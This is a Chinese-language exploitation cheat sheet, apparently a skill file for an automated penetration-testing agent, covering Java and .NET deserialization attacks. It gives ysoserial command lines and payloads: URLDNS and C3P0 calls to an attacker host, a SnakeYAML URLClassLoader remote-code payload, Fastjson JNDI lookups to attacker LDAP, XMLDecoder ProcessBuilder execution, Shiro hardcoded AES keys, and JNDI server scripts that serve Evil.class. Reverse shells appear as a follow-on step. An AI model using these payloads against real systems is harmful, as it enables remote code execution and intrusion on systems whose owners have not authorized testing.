# Java 反序列化 Gadget 链与格式速查 (`java-deserialization`)

## 1. 序列化格式魔数与入口识别

| 格式 | 魔数 / 特征 | 工具 |
|---|---|---|
| Java 原生序列化 | `aced0005`（base64 常以 `rO0AB` 开头） | ysoserial、java-chains、`javaobj` |
| Hessian | `H\x00\x00` / `\x43` 等；`c1`/`H` 开头 | Hessian 专用工具，非 ysoserial |
| JSON 多态 | `{"@type":...}` / `{"@class":...}` | Fastjson/Jackson（漏洞在解析库，不在 ysoserial） |
| Shiro Cookie | `rememberMe=<base64(aced0005...)>` | ysoserial + 硬编码 AES key |
| WebLogic T3/IIOP | T3 协议头 `t3`、`weblogic.rjvm` 报错 | 专用 T3 exploit / 反连 JRMP |
| JNDI lookup | `lookup('ldap://...')` 触发反连 | JNDI RCE 链 |

## 2. 依赖库 → 可用 gadget 链对照

| 目标依赖 | 候选链 | 说明 |
|---|---|---|
| commons-collections 3.1 | CommonsCollections1/3/5/6/7 | 3.2.1+ 有修复但仍有链；优先 6/7（JDK 兼容好） |
| commons-collections4 4.0 | CommonsCollections2/4 | 依赖 cc4 |
| commons-beanutils | CommonsBeanutils1 | Spring/Fastjson 常见 |
| Spring core/beans | Spring1/Spring2 | 依赖 spring-core + beanwrapper |
| Groovy | Groovy1（现代 JDK 可能失效） | 老 JDK 更稳 |
| Hibernate | Hibernate1/Hibernate2 | |
| ROME / Jython / Clojure / Vaadin / MozillaRhino / Myfaces / JBoss | 对应专名链 | 命中具体组件时用 |
| 无任何第三方库 | Jdk7u21（老 JDK） | 仅限特定 JDK 版本 |
| 无回显、需先验证“能反序列化” | URLDNS（纯 JDK，无第三方依赖） | 用外部 DNS/HTTP 回连确认，无 gadget 依赖 |
| RMI 回连 | JRMPClient + `JRMPListener` | 攻击机起 listener，目标回连执行 |

## 3. ysoserial payload 参数格式（注意特殊链）

| Payload | 参数格式 | 示例 |
|---|---|---|
| 大多数命令链 | `<cmd>` | `ysoserial CommonsCollections6 'id'` |
| URLDNS | `<url>`（必须含协议） | `ysoserial URLDNS 'http://attacker/x'` |
| JRMPClient / JRMPListener | `host:port` | `ysoserial JRMPClient '1.2.3.4:1099'` |
| C3P0 | `<base_url>:<classname>` | `ysoserial C3P0 'http://attacker/:Evil'` |
| AspectJWeaver | `<filename>:<base64 Object>` | 需自备序列化对象文件 |
| Myfaces2 | `<base_url>:<classname>` | |
| FileUpload1 / Jython1 | 自定义命令格式 | 参考上游 README |

## 4. JDK 17+ 兼容性（容器内为 OpenJDK 17）
- 容器已通过 `/usr/local/bin/ysoserial` 包装脚本注入全部 `--add-opens`（含 `java.xml` xalan、`java.desktop` swing、`java.management`）与 `--add-exports`（`java.rmi/sun.rmi.*`）。**直接调 `ysoserial` 命令即可**。
- 仍报 `InaccessibleObjectException` / `IllegalAccessError` 说明缺特定模块 opens：可临时 `JAVA_TOOL_OPTIONS` 补充，或改用 `java-chains` 的同链预设。
- 官方已知在本 JDK 上生成失败的链：`CommonsCollections5`、`Vaadin1`、`MozillaRhino1`（`BadAttributeValueExpException.val` 字段类型在新 JDK 改为 `Object`，setter 断言失败）、`Groovy1`（`MethodHandles.Lookup` 构造器签名变化）、`JSON1`（`com.sun.corba...` 已从 JDK 移除）。改用 `CommonsCollections6/7`、`CommonsBeanutils1`、`Spring1/2` 等。
- `ysoserial-all.jar` 内含各链依赖库的移植字节码（jar 约 59MB，解压 130MB+），因此**多数链无需目标端库存在也能“生成”**；但**能否在目标执行仍取决于目标真实 classpath**。

## 5. 无回显环境下的验证顺序

1. `URLDNS` 打外部 DNS（最轻，确认反序列化点存在）。
2. `JRMPClient` + 攻击机 `JRMPListener`（确认可触发二次反连）。
3. 命中具体依赖后用命令链执行 `id` / 写 `./artifacts/proof.txt` 或反弹 shell。
4. 记录每一轮命中/失败到 `record_fact`（`deser/<component>` 或 `negative/deser/<component>`）。

## 5.1 非 gadget 型入口要点

以下入口不需要目标存在任何 gadget 库，`references` 只记判据与最小载荷，具体链仍按目标版本查文档。

**Fastjson `@type`**

- 判据：JSON 里接受 `{"@type":"..."}`；`safeMode` 关闭；版本早于对应修复。
- `JdbcRowSetImpl` + `dataSourceName=ldap://<own-ip>:1389/Exploit` → 走 JNDI（见 §7）。
- `TemplatesImpl` 用 `_bytecodes` 放 base64 class，绕过 `autoType` 白名单限制的历史版本。
- 版本从 `/actuator/env`、错误堆栈或依赖清单确认，不要靠盲发载荷试探。

**Jackson default typing**

- 判据：`ObjectMapper.enableDefaultTyping()` 或 `@JsonTypeInfo`；序列化形状为 `["class.name", {...}]` 或含 `@class` 属性。
- `TemplatesImpl` 与纯 JDK gadget 通常无需第三方链。

**XStream**

- 判据：XML body 直接进入 `fromXML`；版本早于类型白名单（1.4.18 前后收紧）。
- 载荷直接在标签里写类名，如 `<java.util.PriorityQueue>` 包 `TemplatesImpl` 或 `ProcessBuilder` 树。

**SnakeYAML**

- 判据：`new Yaml()` 未传受限于 `Constructor`；`load()` 处理不可信输入。
- `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://..."]]]]`。

**XMLDecoder**

- 判据：`java.beans.XMLDecoder` 读取不可信 XML；老设备常见。
- `<void method="...">` 直接调 setter，`<object class="java.lang.ProcessBuilder">` 实现命令执行。

**Shiro `rememberMe`**

- 判断 key 是否正确：解密失败表现为 padding 错误而非反序列化错误，两者要分清。
- 硬编码 key 常见值：`kPH+bIxk5D2deZiIxcaaaA==`（及其大量泄露的同类）。
- 流程：AES 解密 → 换成 §2 的命令链 → 重新 AES 加密 → base64 回填。

**WebLogic T3/IIOP**

- 判据：`t3` 协议头可连，或错误里出现 `weblogic.rjvm`。
- 认证前即接受序列化对象；常用打法为 T3 载荷触发 `JRMP` 回连到 `JRMPListener`，绕开目标 classpath 限制。

## 6. 容器内其他 Java 安全工具（`PATH` 直接可用）

> **JDK 17+ 调用约定**：`ysoserial` 已用包装脚本预置 `--add-opens` / `--add-exports`，**直接调 `ysoserial <Payload> '<cmd>' > payload.bin`，严禁手写裸 `java -jar`**（否则抛 `IllegalAccessError`）。镜像已装完整 JDK（openjdk-17-jdk-headless），`javac`/`jar`/`jmod` 可直接现场编译；若 `javac: command not found` 说明运行在旧镜像上，改用 `java-chains` 现成 payload，不要遍历 `/usr/lib/jvm` 找 JDK。

| 命令 | 用途 | 典型用法 |
|---|---|---|
| `ysoserial` | frohoff ysoserial 全量 jar（JDK17 已配 `--add-opens`） | `ysoserial CommonsCollections6 'id' > p.bin` |
| `java-chains` / `chains` | 离线链式预设库 + 生成器 | `java-chains generate preset --execution local --preset-id <id> --payload '<cmd>' --out p.bin --json` |
| `jndi-exploit` | 一键起 HTTP(8180)+RMI(1099)+LDAP(1389) 并输出全部 JNDI 链接（welk1n JNDI-Injection-Exploit） | `jndi-exploit -C '<cmd>' -A <attacker-ip>` |
| `rmg` | RMI 扫描/枚举/JRMP 监听/序列化攻击/rogue JMX（remote-method-guesser） | `rmg scan <host> <port>` / `rmg listen -i <ip>` / `rmg enum <host> <port>` |
| `serdump` | 解析 `aced0005` / hex 序列化字节流结构（SerializationDumper） | `serdump -r p.bin` / `serdump -b in out` |
| `ysoserial-net` | .NET 反序列化 gadget 生成（mono 运行） | `ysoserial-net -g <Gadget> -f BinaryFormatter -c '<cmd>' -o base64` |
| `javac` / `jar` / `jmod` | 现场编译自定义 ObjectFactory / Reference / 测试类，打包 JAR/WAR | `javac -cp . Evil.java && jar cf evil.jar Evil.class` |
| `cfr` | Java 反编译（jar/class → 源码） | `cfr target.jar --outputdir ./src` |

### ysoserial.net 在 Linux(mono) 下实测可用的 gadget

mono 无 WPF(`PresentationCore`)，下列 gadget **实测可生成**（其余如 `TypeConfuseDelegate`、`DataSet`、`TextFormattingRunProperties`、`ObjRef`、`WindowsIdentity`、`ClaimsPrincipal`、`ActivitySurrogateSelector` 等在 mono 上会抛 `NullReferenceException`/`FileNotFound`，不要浪费时间）：

`ActivatorUrl`、`GetterCompilerResults`、`GetterSecurityException`、`GetterSettingsPropertyValue`、`ObjectDataProvider`、`SessionViewportState`、`SessionSecurityTokenHandler`、`TransactionManagerReenlist`、`TypeConfuseDelegateMono`、`ViewState`

> 优先 `TypeConfuseDelegateMono`（mono 专用、体积小）与 `ObjectDataProvider`。生成后同样需按目标 formatter（BinaryFormatter/LosFormatter/Json.Net 等）选择，并用 `serdump` 或直接投递验证。

## 7. JNDI/LDAP 脚手架（禁止手搓 BER）

`scripts/jndi_ref_probe.py` 支持 `reference` / `serialized` / `referral` 三模式与 LDAPS 自签证书：

```bash
# 1) ResourceRef 工厂类（配合自建 HTTP 托管 Evil.class）
python3 /opt/suisei-skills/java-deserialization/scripts/jndi_ref_probe.py --port 1389 \
  --mode reference --class-name Evil --factory Evil --codebase http://<ip>:8000/

# 2) 直接回 javaSerializedData（ysoserial 产物）
ysoserial CommonsCollections6 'id' > ./artifacts/cc6.bin
python3 /opt/suisei-skills/java-deserialization/scripts/jndi_ref_probe.py --port 1389 \
  --mode serialized --serialized-file ./artifacts/cc6.bin

# 3) LDAPS（目标只接受 ldaps:// 时）
python3 /opt/suisei-skills/java-deserialization/scripts/jndi_ref_probe.py --port 636 --tls \
  --mode reference --factory Evil --codebase http://<ip>:8000/

# 4) referral 跳转到别的服务
python3 .../jndi_ref_probe.py --port 1389 --mode referral --referral-url ldap://<ip2>:1389/x
```

若只想“起服务拿现成链接”、不关心定制，直接用 `jndi-exploit -C '<cmd>' -A <ip>` 更省事。
